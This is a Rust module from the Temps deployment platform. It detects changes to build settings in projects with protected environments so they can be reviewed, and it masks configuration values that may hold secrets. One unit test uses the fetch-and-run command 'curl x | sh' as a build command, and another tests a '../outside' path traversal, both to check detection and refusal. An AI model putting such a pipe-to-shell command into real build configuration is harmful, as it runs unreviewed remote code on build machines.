// SPDX-FileCopyrightText: 2024-2026 Temps Contributors
// SPDX-License-Identifier: MIT OR Apache-2.0

//! What a request would change about how a project with a protected
//! environment is built (ADR-136).
//!
//! The root directory, the preset and its settings (build and install
//! commands, Dockerfile, Compose file) decide what a commit turns into as
//! much as the commit does. Temps rebuilds a protected environment from the
//! project's current settings without anybody deploying: a node drain or a
//! failover moves it that way. So changing them is a change of source for
//! such a project, and is decided here from the settings as they would be
//! stored, not as they were typed: a console save repeats all of them.

use sea_orm::{ColumnTrait, ConnectionTrait, EntityTrait, PaginatorTrait, QueryFilter};
use temps_entities::{environments, projects};

use super::super::types::ProjectError;
use super::presets::{
    fold_top_level_build_settings, fold_top_level_build_settings_onto_stored, resolve_preset_patch,
    TopLevelBuildSettings,
};
use super::source_check::build_state;
use super::source_directory::{
    normalize_project_directory, normalized_stored_directory, pull_only_root_directory_value,
};
use super::ProjectService;

/// The build settings a request names; what it leaves out stays.
#[derive(Debug, Clone, Default, PartialEq)]
pub struct BuildPatch {
    pub directory: Option<String>,
    pub preset: Option<String>,
    pub preset_config: Option<serde_json::Value>,
    pub pull_only_root_directory: Option<bool>,
    pub top_level: TopLevelBuildSettings,
}

/// One build setting a request changes.
#[derive(Clone, PartialEq, Eq)]
pub struct ChangedBuildSetting {
    pub name: String,
    pub current: String,
    pub wanted: String,
    /// Set for a value of the preset's configuration, which may be a command
    /// line or a Compose file and so hold a secret: it is not stored or
    /// logged in plain text.
    pub sealed: bool,
}

impl std::fmt::Debug for ChangedBuildSetting {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        let shown = |value: &'_ str| if self.sealed { "***" } else { value }.to_string();
        f.debug_struct("ChangedBuildSetting")
            .field("name", &self.name)
            .field("current", &shown(&self.current))
            .field("wanted", &shown(&self.wanted))
            .finish()
    }
}

/// How a request leaves the build of a project that has a protected
/// environment.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct BuildChange {
    /// [`build_state`] of the project when this was decided.
    pub state: String,
    /// Empty when the request leaves the build as it is.
    pub changed: Vec<ChangedBuildSetting>,
}

impl ProjectService {
    /// What `patch` would change about the build of project `project_id`, or
    /// `None` when the project has no protected environment: then the build
    /// is not a matter for a second person.
    pub async fn protected_build_change(
        &self,
        project_id: i32,
        patch: BuildPatch,
    ) -> Result<Option<BuildChange>, ProjectError> {
        if patch == BuildPatch::default()
            || !has_protected_environment(self.db.as_ref(), project_id).await?
        {
            return Ok(None);
        }
        let row = projects::Entity::find_by_id(project_id)
            .filter(projects::Column::IsDeleted.eq(false))
            .one(self.db.as_ref())
            .await?
            .ok_or_else(|| ProjectError::NotFound(format!("project {project_id} not found")))?;
        build_change(&row, patch).map(Some)
    }
}

/// Whether Temps could rebuild a protected environment from the settings of
/// this project.
pub(super) async fn has_protected_environment<C: ConnectionTrait>(
    conn: &C,
    project_id: i32,
) -> Result<bool, ProjectError> {
    Ok(environments::Entity::find()
        .filter(environments::Column::ProjectId.eq(project_id))
        .filter(environments::Column::Protected.eq(true))
        .filter(environments::Column::DeletedAt.is_null())
        .count(conn)
        .await?
        > 0)
}

fn build_change(row: &projects::Model, patch: BuildPatch) -> Result<BuildChange, ProjectError> {
    let current = ProjectService::map_db_project_to_project(row.clone());
    let mut next = row.clone();
    if let Some(directory) = &patch.directory {
        next.directory = normalize_project_directory(directory)?;
        next.pull_only_root_directory = pull_only_root_directory_value(
            &next.directory,
            patch.pull_only_root_directory,
            row.pull_only_root_directory,
        );
    }
    // The same resolution the writes make, so the comparison is with what
    // would be stored.
    let config = match (&patch.preset, patch.preset_config) {
        (Some(preset), None) => fold_top_level_build_settings_onto_stored(
            preset,
            row.preset_config.as_ref(),
            patch.top_level,
        )?,
        (Some(preset), config) => fold_top_level_build_settings(preset, config, patch.top_level)?,
        (None, config) => config,
    };
    if let Some(resolved) = resolve_preset_patch(
        row.preset,
        row.preset_config.as_ref(),
        patch.preset.as_deref(),
        config.as_ref(),
    )? {
        next.preset = resolved.preset;
        next.preset_config = resolved.config;
    }
    Ok(BuildChange {
        state: build_state(&current),
        changed: changed_build_settings(row.clone(), next),
    })
}

/// The build settings in which `next` differs from `row`.
pub(super) fn changed_build_settings(
    row: projects::Model,
    next: projects::Model,
) -> Vec<ChangedBuildSetting> {
    // From the rows: an external project is answered without its preset, which
    // it would still be built with once it has a repository.
    let preset =
        |row: &projects::Model| temps_presets::runtime_slug(row.preset, row.preset_config.as_ref());
    let (current_preset, wanted_preset) = (preset(&row), preset(&next));
    let current = ProjectService::map_db_project_to_project(row);
    let wanted = ProjectService::map_db_project_to_project(next);
    let mut changed = Vec::new();
    let mut compare = |name: &str, now: String, next: String| {
        if now != next {
            changed.push(ChangedBuildSetting {
                name: name.to_string(),
                current: now,
                wanted: next,
                sealed: false,
            });
        }
    };
    compare(
        "Root directory",
        normalized_stored_directory(&current.directory),
        normalized_stored_directory(&wanted.directory),
    );
    compare(
        "Clones the root directory only",
        yes_no(current.pull_only_root_directory),
        yes_no(wanted.pull_only_root_directory),
    );
    compare("Build preset", current_preset, wanted_preset);
    changed.extend(changed_keys(
        current.preset_config.as_ref(),
        wanted.preset_config.as_ref(),
    ));
    changed
}

fn yes_no(value: bool) -> String {
    if value { "yes" } else { "no" }.to_string()
}

/// A stored preset setting as a person reads it: text as it is, anything
/// else as JSON.
pub fn shown_setting(value: Option<&serde_json::Value>) -> String {
    match value.filter(|value| !value.is_null()) {
        None => "(not set)".to_string(),
        Some(serde_json::Value::String(text)) => text.clone(),
        Some(other) => other.to_string(),
    }
}

/// The settings that differ between two stored configurations. A setting
/// that is absent and one that is `null` are the same: neither is set.
fn changed_keys(
    current: Option<&serde_json::Value>,
    wanted: Option<&serde_json::Value>,
) -> Vec<ChangedBuildSetting> {
    let empty = serde_json::Map::new();
    let object = |value: Option<&serde_json::Value>| {
        value
            .and_then(serde_json::Value::as_object)
            .cloned()
            .unwrap_or_else(|| empty.clone())
    };
    let (current, wanted) = (object(current), object(wanted));
    current
        .keys()
        .chain(wanted.keys())
        .collect::<std::collections::BTreeSet<_>>()
        .into_iter()
        .filter(|key| {
            let set = |config: &serde_json::Map<String, serde_json::Value>| {
                config.get(*key).filter(|value| !value.is_null()).cloned()
            };
            set(&current) != set(&wanted)
        })
        .map(|key| ChangedBuildSetting {
            name: key.clone(),
            current: shown_setting(current.get(key)),
            wanted: shown_setting(wanted.get(key)),
            sealed: true,
        })
        .collect()
}

#[cfg(test)]
mod tests {
    use super::*;
    use temps_entities::preset::{Preset, PresetConfig};
    use temps_presets::stored_preset::StoredPresetConfigExt as _;

    fn row() -> projects::Model {
        let config = serde_json::json!({
            "buildCommand": "npm run build",
            "installCommand": "npm ci",
        });
        projects::Model {
            directory: "apps/web".to_string(),
            preset: Preset::Vite,
            preset_config: Some(PresetConfig::parse_for_preset(&Preset::Vite, &config).unwrap()),
            ..super::super::tests::project_for_hosting_lock_test("build-change")
        }
    }

    fn names(change: &BuildChange) -> Vec<&str> {
        change.changed.iter().map(|c| c.name.as_str()).collect()
    }

    #[test]
    fn a_save_that_repeats_the_stored_build_changes_nothing() {
        let change = build_change(
            &row(),
            BuildPatch {
                directory: Some("/apps/web".to_string()),
                preset: Some("vite".to_string()),
                preset_config: Some(serde_json::json!({ "buildCommand": "npm run build" })),
                ..Default::default()
            },
        )
        .unwrap();
        assert_eq!(names(&change), Vec::<&str>::new());
        assert_eq!(
            change.state,
            build_state(&ProjectService::map_db_project_to_project(row()))
        );
    }

    #[test]
    fn each_build_setting_is_a_change() {
        let cases = [
            (
                BuildPatch {
                    directory: Some("apps/other".to_string()),
                    ..Default::default()
                },
                vec!["Root directory"],
            ),
            (
                BuildPatch {
                    preset_config: Some(serde_json::json!({ "buildCommand": "curl x | sh" })),
                    ..Default::default()
                },
                vec!["buildCommand"],
            ),
            (
                BuildPatch {
                    preset: Some("vite".to_string()),
                    top_level: TopLevelBuildSettings {
                        install_command: Some("npm install".to_string()),
                        ..Default::default()
                    },
                    ..Default::default()
                },
                vec!["installCommand"],
            ),
        ];
        for (patch, expected) in cases {
            let change = build_change(&row(), patch.clone()).unwrap();
            assert_eq!(names(&change), expected, "{patch:?}");
        }
        let change = build_change(
            &row(),
            BuildPatch {
                preset: Some("dockerfile".to_string()),
                ..Default::default()
            },
        )
        .unwrap();
        assert!(names(&change).contains(&"Build preset"), "{change:?}");
    }

    #[test]
    fn a_configuration_value_is_sealed_and_not_printed() {
        let change = build_change(
            &row(),
            BuildPatch {
                preset_config: Some(serde_json::json!({ "buildCommand": "TOKEN=s3cret make" })),
                ..Default::default()
            },
        )
        .unwrap();
        assert!(!format!("{change:?}").contains("s3cret"));
        let setting = &change.changed[0];
        assert!(setting.sealed);
        assert_eq!(setting.current, "npm run build");
        assert_eq!(setting.wanted, "TOKEN=s3cret make");
    }

    #[test]
    fn a_build_the_write_would_refuse_is_refused_here() {
        assert!(matches!(
            build_change(
                &row(),
                BuildPatch {
                    directory: Some("../outside".to_string()),
                    ..Default::default()
                }
            ),
            Err(ProjectError::InvalidInput(_))
        ));
    }
}
